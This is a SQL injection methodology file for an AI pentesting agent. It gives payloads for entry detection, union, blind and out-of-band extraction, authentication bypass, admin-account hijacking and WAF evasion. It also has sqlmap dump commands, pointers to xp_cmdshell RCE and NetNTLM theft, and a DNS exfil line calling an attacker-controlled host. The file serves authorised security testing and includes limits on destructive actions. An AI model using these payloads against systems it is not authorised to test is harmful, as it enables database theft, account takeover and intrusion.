---
name: sql_injection
description: SQL Injection — entry-point/context detection, back-end fingerprinting, all exploitation classes (union / error / boolean-blind / error-blind / time-blind / stacked / OOB), identifier/structure injection (ORDER BY, SELECT-list, filter-AST — where prepared statements DON'T help), auth bypass, insert/second-order, WAF bypass, and agent-executable tooling (sqlmap on the VPS). Organized from HackTricks.
---

# SQL Injection

An attacker interferes with the app's DB queries → read/modify/delete data (other users', anything
the app can reach), auth bypass, and on some stacks RCE/DoS. Organized from the HackTricks SQLi
guide + PayloadsAllTheThings. **Two very different contexts** — keep them straight:
- **Value context** (classic — input inside a string/number literal). Prepared statements fix this.
- **Identifier/structure context** (`ORDER BY`, `SELECT`-list, column/table names, filter→SQL
  converters). **Prepared statements do NOT protect this** — bind params only protect *values*, not
  identifiers. This is where a lot of "unfindable" SQLi lives (see the section below).

## 1. Entry-point / context detection (escape the query)

Find how your input sits in the query by trying escapes and watching for a break/error:
`[nothing]  '  "  `` `  ')  ")  `` `) ``  '))  "))  `` `)) `` `. Then **fix** the query — balance it so
it stays valid, or just append a comment to kill the rest. Error messages or a working-vs-broken
content diff make this much faster. (List in `payloads/entry_detection.txt`.)

**Comments** — MySQL: `#`, `-- ` (space after!), `/* */`, `/*! ... */`; PostgreSQL/MSSQL/SQLite:
`--`, `/* */`; Oracle: `--`; HQL: no comments.

## 2. Confirm the injection

- **Boolean**: `?username=Peter` vs `?username=Peter' or '1'='1` returning the same content = SQLi.
  `1 or 1=1--` / `1' or 1=1--` / `1" or 1=1--` → true; `1 and 1=2--` → false.
- **Math**: `?id=1` and `?id=2-1` returning the same result = SQLi.
- **Timing** (blind, when no visible diff): concat a slow op — MySQL `sleep(10)`, PG `pg_sleep(10)`,
  MSSQL `WAITFOR DELAY '0:0:10'`, Oracle `DBMS_PIPE.RECEIVE_MESSAGE`, SQLite `RANDOMBLOB`. Payloads in
  `payloads/sleep_payloads.txt`. **Confirm timing with repeats + a baseline** — one slow response
  isn't proof.

## 3. Identify the back-end

Run a function only one DBMS has (`connection_id()`→MySQL, `@@CONNECTIONS`→MSSQL, `ROWNUM`→Oracle,
`5::int`→PostgreSQL, `sqlite_version()`→SQLite, …) as a boolean and see if it's true. Table in
`payloads/backend_fingerprint.txt`. Or print `version()` if output is visible.

## 4. Exploitation — pick by what you can see

- **Union-based** (query output visible — best): find the column count with `ORDER BY n`/`GROUP BY n`
  until it breaks, then `UNION SELECT null,null,…` (nulls fit any type). Extract via `information_schema`
  with `group_concat` (db → tables → columns). Payloads in `payloads/union_extract.txt`.
- **Hidden union** (output visible but union seems impossible) → treat as blind, recover the backend
  query, then close it and append your union.
- **Error-based** (errors visible, output not): leak data through the error message, e.g. the
  `extractvalue`/`floor(rand())` count trick.
- **Boolean blind** (true/false content diff): dump char-by-char with `SUBSTR(...,1,1)='A'`.
- **Error blind** (only error/no-error distinguishable): force an error on a correct guess —
  `AND (SELECT IF(1,(SELECT ...),'a'))-- -`.
- **Time blind** (no diff at all): `sleep` fires only when the guessed char is correct.
- **Stacked queries** (`;QUERY2` — MySQL/MSSQL/PostgreSQL; **not** Oracle): results aren't returned,
  so use for blind → trigger a DNS lookup / conditional error / delay.
- **OOB exfil** (nothing else works): make the DB call out to a host you control (interactsh — see
  `../../methodology/agent_tooling.md`). DNS: `load_file(concat('\\\\',version(),'.<oast>\\a'))`;
  Oracle XXE `extractvalue(xmltype(...http://...<oast>...))`. In `payloads/oob.txt`.

## DBMS-specific techniques & escalation (SQLi → file read / SSRF / RCE)

Once the back-end is known, its own quirks and **escalation primitives** matter — per-DBMS references:
- **`dbms/mysql.md`** — functions, WAF bypasses (`innodb_table_stats`, `/**/`, FTS BOOLEAN-MODE oracle,
  `updatexml` error-exfil), and **FILE priv → `LOAD_FILE` / `INTO DUMPFILE` UDF → SSRF/RCE**.
- **`dbms/mssql.md`** — AD enumeration, `FOR JSON` one-shot dump, **SSRF to cloud metadata via a CLR
  UDF**, UNC file-read / **NetNTLM coercion** (`xp_dirtree`, `OPENROWSET BULK`, DMFs), **`xp_cmdshell`
  RCE**, and MSSQL WAF bypasses (stacked without `;`, `exec()` smuggling).
- **`dbms/ms_access.md`** — TOP/LAST (no LIMIT), chaining-equals `Mid` exfil, filesystem inference,
  and **remote-table UNC → NetNTLM theft / RCE** (CVE-2021-28455).

**The escalation is the high-impact part:** a plain data-read SQLi often escalates to **local file
read**, **SSRF** (reach cloud metadata / internal services), **NetNTLM theft** (relay/crack), or
**RCE**. Always check the required privilege first (`secure_file_priv`, `fn_my_permissions`), prove it
benignly, and get explicit go-ahead before anything destructive or before executing OS commands.

## 5. Automated exploitation → `sqlmap` (on the VPS)

`sqlmap` is the agent-executable engine (installed on the VPS — heavy dumping fires many requests, so
run it there, low-and-slow). **Understand the injection manually first**, then let sqlmap do the
tedious extraction — don't fire it blindly at everything.

```bash
sqlmap -r request.txt --batch                # from a saved request (best — carries headers/cookies)
sqlmap -u 'https://t/x?id=1' --batch --level 3 --risk 2 --dbms mysql
        --dbs / --tables -D <db> / --dump -T <t>     # enumerate then dump
        --technique=BEUST  --tamper=space2comment    # pick techniques; WAF tampers
        --delay 1 --threads 1                        # low-and-slow on the VPS
```
`Atlas` (`~/Atlas` on the VPS) suggests which `--tamper` scripts to try against a given WAF.

## 6. Authentication bypass

- **Login-bypass list** — use each line as the username, password `Pass1234` (list in
  `payloads/auth_bypass.txt`).
- **Raw-hash bypass** — `pass = '".md5($password,true)."'`: `md5("ffifdyop",true)` yields SQL-ish
  bytes → bypass.
- **Injected hash** — `admin' AND 1=0 UNION ALL SELECT 'admin','<md5-of-known-pw>'`.
- **GBK / multibyte** — when `'` is escaped, `%bf%27`/`%a8%27` can form a valid quote:
  `%bf' or 1=1 -- -` (python helper in `payloads/auth_bypass.txt`).
- **Polyglot** — `SLEEP(1) /*' or SLEEP(1) or '" or SLEEP(1) or "*/`.

## 7. Insert / second-order / data-modify

- **Overwrite the master object** — create `AdMIn`, `admin=`, or via **SQL truncation** (`admin` +
  many spaces + `a` when there's a length limit) to hijack `admin` (note: fails on modern MySQL,
  which errors on over-length inserts).
- **`ON DUPLICATE KEY UPDATE`** — insert a decoy + the admin's email → updates the admin's password.
- **Create 2 accounts at once / hex-dec extraction** — exfil data through a signup that stores your
  input (payloads in `payloads/insert_attacks.txt`).

## 8. Identifier / structure injection (prepared statements DON'T help — high value)

Bind parameters protect *values*, not *identifiers*. Hunt these:
- **SELECT-list / column / table-name injection** — `$q = "SELECT $fieldname FROM $tablename WHERE
  id=?"` — inject a subquery into the field position:
  `(SELECT token FROM userauthtoken WHERE userid=1)`. Works even with a bound `id`.
- **`ORDER BY` / sort param** — `ORDER BY `$sort`` from a user-controlled `sort=` (PDO can't bind
  identifiers; backticks don't sanitize). **Signal:** a `sort=column` POST param; changing it breaks
  the query or reorders output.
- **Filter-AST / JSON predicate converters** — a framework turns a filter into
  `JSON_VALUE(metadata,'$.department') = '<value>'` without escaping → `' OR '1'='1`.

## 9. WAF bypass

- **No spaces** — `%09 %0A %0B %0C %0D %A0`, `/**/`, or parentheses `(1)and(1)=(1)`.
- **No commas** — `LIMIT 1 OFFSET 0`, `SUBSTR('SQL' FROM 1 FOR 1)`, `JOIN` instead of `SELECT 1,2,3`.
- **Blacklisted keywords** — case (`AnD`), equivalents (`AND`→`&&`→`%26%26`, `OR`→`||`, `=`→`LIKE`/
  `REGEXP`/`RLIKE`, `>X`→`not between 0 and X`, `WHERE`→`HAVING`).
- **Scientific notation** — `-1' or 1.e(1) or '1'='1`.
- **Column-name restriction** — `0 UNION SELECT * FROM flag`, or `F.3` subquery to read a column
  without naming it.
- **Routed SQLi** — hex-encode a nested `union select …` so the injectable query feeds the output query.
- Full set in `payloads/waf_bypass.txt`. Let **Atlas** suggest `sqlmap --tamper` scripts.

## False positives & validation

- Confirm with a **controlled boolean AND math AND time** signal, repeated — a single anomaly (WAF,
  rate-limit, caching, network) is not proof. Time-based especially: baseline vs delayed, several runs.
- **Prove impact benignly** — extract a harmless marker (`version()`, `current_database()`, one
  non-sensitive row). **Never** `DROP`/`DELETE`/`UPDATE` real data or mass-dump PII; stop at proof of
  read. Second-order/insert attacks that modify data are destructive — get explicit go-ahead.

## Tools

`sqlmap` (primary, VPS), `Atlas` (tamper suggester), `ghauri` (alt), PayloadsAllTheThings SQLi,
`sqlwiki.netspi.com`, carlospolop `Auto_Wordlists/sqli.txt` (detection wordlist), interactsh (OOB).

## Reporting Notes

State the **DBMS + version**, the **injection point + type** (union/error/boolean/time/oob/identifier),
the exact payload, and what you *demonstrably* read (the benign marker) — not a full dump. Severity by
data reachable and whether write/stacked/RCE is possible.

---

Supporting files:
- `payloads/entry_detection.txt` — context escapes + comments + boolean/math confirmation
- `payloads/sleep_payloads.txt` — time-based (per-DBMS) sleep payloads
- `payloads/backend_fingerprint.txt` — one-DBMS-only functions to identify the back-end
- `payloads/union_extract.txt` — column-count + information_schema extraction
- `payloads/auth_bypass.txt` — login bypass, raw/injected hash, GBK, polyglot
- `payloads/insert_attacks.txt` — truncation, ON DUPLICATE KEY, 2-accounts, hex/dec exfil
- `payloads/waf_bypass.txt` — no-space/no-comma/keyword/scientific-notation/routed bypasses
- `payloads/oob.txt` — DNS / XXE out-of-band exfiltration
- `dbms/mysql.md` · `dbms/mssql.md` · `dbms/ms_access.md` — per-DBMS techniques + escalation (file/SSRF/RCE)

`sqli-agent` reads this file first, then `../../methodology/agent_tooling.md`. Heavy dumping / sqlmap
runs on the VPS, low-and-slow.
